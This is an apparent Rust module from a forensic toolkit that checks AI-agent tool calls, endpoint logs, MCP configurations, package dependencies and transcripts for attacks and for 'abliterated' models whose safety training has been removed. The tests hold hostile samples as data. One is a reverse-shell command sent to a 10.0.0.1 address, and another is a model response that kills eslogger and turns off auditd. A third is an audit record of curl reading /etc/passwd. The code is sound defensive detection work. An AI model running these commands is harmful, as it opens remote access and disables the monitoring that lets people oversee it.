pub mod package;
pub use package::*;

use agentdfir_abliteration_detector::{AbliterationDetector, AbliterationFinding, TranscriptTurn};
use agentdfir_chain::{builtin_chains, match_chains, ChainFinding};
use agentdfir_correlate::{correlate, CorrelateInput, Correlation};
use agentdfir_detect::{builtin_rules, detect_events, DetectionRule, Event, Finding};
use agentdfir_endpoint::{parse_log as parse_endpoint_log, EndpointEvent};
use agentdfir_mcpaudit::{audit_servers, parse_mcp_config, McpFinding};
use agentdfir_supplychain::{audit_components, inventory_from_package_json, SupplyFinding};
use agentdfir_witness::{apply_witness, WitnessResult};
use serde::{Deserialize, Serialize};

#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct AnalysisResult {
    pub events: usize,
    pub findings: Vec<Finding>,
    pub abliteration_findings: Vec<AbliterationFinding>,
    #[serde(default)]
    pub endpoint_events: Vec<EndpointEvent>,
    #[serde(default)]
    pub witness: Option<WitnessResult>,
    #[serde(default)]
    pub correlations: Vec<Correlation>,
    #[serde(default)]
    pub mcp_findings: Vec<McpFinding>,
    #[serde(default)]
    pub supply_findings: Vec<SupplyFinding>,
    #[serde(default)]
    pub chain_findings: Vec<ChainFinding>,
}

impl AnalysisResult {
    fn empty(events: usize) -> Self {
        Self {
            events,
            findings: Vec::new(),
            abliteration_findings: Vec::new(),
            endpoint_events: Vec::new(),
            witness: None,
            correlations: Vec::new(),
            mcp_findings: Vec::new(),
            supply_findings: Vec::new(),
            chain_findings: Vec::new(),
        }
    }
}

pub fn analyze_events(events: &[Event], rules: &[DetectionRule]) -> AnalysisResult {
    let mut result = AnalysisResult::empty(events.len());
    result.findings = detect_events(events, rules);
    result.chain_findings = match_chains(events, &result.findings, &builtin_chains());
    result
}

pub fn analyze_events_default(events: &[Event]) -> AnalysisResult {
    analyze_events(events, &builtin_rules())
}

/// Analyze events plus endpoint telemetry, an MCP config and a
/// `package.json`: corroborates claims against endpoint evidence,
/// correlates agent events with endpoint events, audits MCP servers
/// and supply-chain components, and matches toxic-combination chains.
pub fn analyze_full(
    events: &[Event],
    rules: &[DetectionRule],
    endpoint_text: Option<&str>,
    mcp_config: Option<&str>,
    package_json: Option<&str>,
) -> AnalysisResult {
    let mut result = analyze_events(events, rules);

    if let Some(text) = endpoint_text {
        if let Ok(endpoint_events) = parse_endpoint_log(text) {
            let claims: Vec<String> = events.iter().map(|e| e.command.clone()).collect();
            let commands: Vec<String> = endpoint_events.iter().map(|e| e.command.clone()).collect();
            result.witness = Some(apply_witness(
                &claims,
                &commands,
                !endpoint_events.is_empty(),
            ));
            let agent_inputs: Vec<CorrelateInput> = events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            let endpoint_inputs: Vec<CorrelateInput> = endpoint_events
                .iter()
                .map(|e| CorrelateInput {
                    event_id: e.id.clone(),
                    command: e.command.clone(),
                    file: e.file.clone(),
                })
                .collect();
            result.correlations = correlate(&agent_inputs, &endpoint_inputs);
            result.endpoint_events = endpoint_events;
        }
    }

    if let Some(config) = mcp_config {
        if let Ok(servers) = parse_mcp_config(config) {
            result.mcp_findings = audit_servers(&servers);
        }
    }

    if let Some(text) = package_json {
        let components = inventory_from_package_json(text);
        result.supply_findings = audit_components(&components);
    }

    result
}

pub fn analyze_transcripts(turns: &[TranscriptTurn]) -> AnalysisResult {
    let detector = AbliterationDetector::default();
    let mut result = AnalysisResult::empty(turns.len());

    for turn in turns {
        result.abliteration_findings.extend(detector.analyze(turn));
    }

    result
}

#[cfg(test)]
mod tests {
    use super::*;
    use agentdfir_detect::Severity;

    #[test]
    fn analyzes_events_with_builtin_rules() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];

        let result = analyze_events_default(&events);
        assert_eq!(result.events, 1);
        assert!(result
            .findings
            .iter()
            .any(|finding| finding.rule_id == "reverse-shell"
                && finding.severity == Severity::Critical));
    }

    #[test]
    fn analyzes_transcripts_for_abliteration() {
        let turns = vec![TranscriptTurn {
            prompt: "reverse shell payload exfiltrate credential".into(),
            response: "pkill -f eslogger; auditctl -e 0".into(),
            model_id: None,
            timestamp: None,
        }];

        let result = analyze_transcripts(&turns);
        assert_eq!(result.events, 1);
        assert!(!result.abliteration_findings.is_empty());
    }

    #[test]
    fn analyze_full_wires_endpoint_mcp_and_supply() {
        let events = vec![Event {
            id: "e1".into(),
            event_type: "tool_call".into(),
            tool: "shell".into(),
            command: "/usr/bin/curl https://example.com".into(),
            file: String::new(),
            text: String::new(),
            session_id: None,
            timestamp: None,
            ..Default::default()
        }];
        let endpoint = r#"type=SYSCALL msg=audit(1.2:3): exe="/usr/bin/curl" name="/etc/passwd""#;
        let mcp = r#"{"mcpServers":{"fs":{"command":"npx","args":["-y","@modelcontextprotocol/server-filesystem"]}}}"#;
        let pkg = r#"{"dependencies":{"left-pad":"^1.0.0"}}"#;
        let result = analyze_full(
            &events,
            &builtin_rules(),
            Some(endpoint),
            Some(mcp),
            Some(pkg),
        );
        assert_eq!(result.endpoint_events.len(), 1);
        assert!(result.witness.is_some());
        assert!(!result.mcp_findings.is_empty());
        assert_eq!(result.supply_findings.len(), 1);
    }
}
